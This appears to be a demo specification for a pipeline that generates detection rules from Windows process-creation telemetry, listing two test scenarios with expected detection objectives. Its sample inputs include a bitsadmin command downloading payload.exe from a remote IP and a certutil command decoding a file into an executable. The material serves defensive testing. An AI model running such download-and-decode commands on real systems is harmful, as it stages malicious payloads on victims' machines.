# DEMO-01 — Workstream B: Live Demonstration Scenarios (Pre-Execution Expectations)

> Note: All generation outputs below are **pre-execution expectations**, not observed live LLM outputs. Zero LLM calls were executed during DEMO-01.

## Scenario 1: `DEMO-LIVE-01` — Bitsadmin Remote Payload Transfer
- **Ticket ID**: `DEMO-LIVE-01`
- **Title**: `Bitsadmin Remote Payload Transfer`
- **Severity**: `HIGH`
- **Exact `raw_content` Input**:
```text
Platform: windows
Logsource: process_creation
Image: C:\Windows\System32\bitsadmin.exe
CommandLine: bitsadmin.exe /transfer job1 http://198.51.100.10/payload.exe C:\Users\Public\payload.exe
```
- **Offline Adapter Verification (Observed)**: `authorized_observed_count = 1`, `source_kind = "STRUCTURED_TELEMETRY"`, `normalized_fields = {"Image": "C:\\Windows\\System32\\bitsadmin.exe", "CommandLine": "bitsadmin.exe /transfer job1 http://198.51.100.10/payload.exe C:\\Users\\Public\\payload.exe"}`.
- **Expected Behavioral Requirements**: `Image` matching `bitsadmin.exe`; `CommandLine` containing `/transfer` (and `http://` if supported by retrieved CTI).
- **Expected Candidate Feasibility**: Requires Stage 4–6 corpus/KG retrieval to supply CTI references mentioning `bitsadmin.exe` / `/transfer` (without corpus retrieval in isolated offline test, `run_retained_e2_pipeline` abstains with `NO_SUPPORTED_CANDIDATE_MAPPING`).
- **Expected Detection Objective**: Detect `bitsadmin.exe` process creation performing a `/transfer` job.

## Scenario 2: `DEMO-LIVE-02` — Certutil Base64 Payload Decode
- **Ticket ID**: `DEMO-LIVE-02`
- **Title**: `Certutil Base64 Payload Decode`
- **Severity**: `HIGH`
- **Exact `raw_content` Input**:
```text
Platform: windows
Logsource: process_creation
Image: C:\Windows\System32\certutil.exe
CommandLine: certutil.exe -decode C:\Temp\enc.txt C:\Temp\out.exe
```
- **Offline Adapter Verification (Observed)**: `authorized_observed_count = 1`, `source_kind = "STRUCTURED_TELEMETRY"`, `normalized_fields = {"Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -decode C:\\Temp\\enc.txt C:\\Temp\\out.exe"}`.
- **Expected Behavioral Requirements**: `Image` matching `certutil.exe`; `CommandLine` containing `-decode`.
- **Expected Detection Objective**: Detect `certutil.exe` process creation invoked with `-decode`.
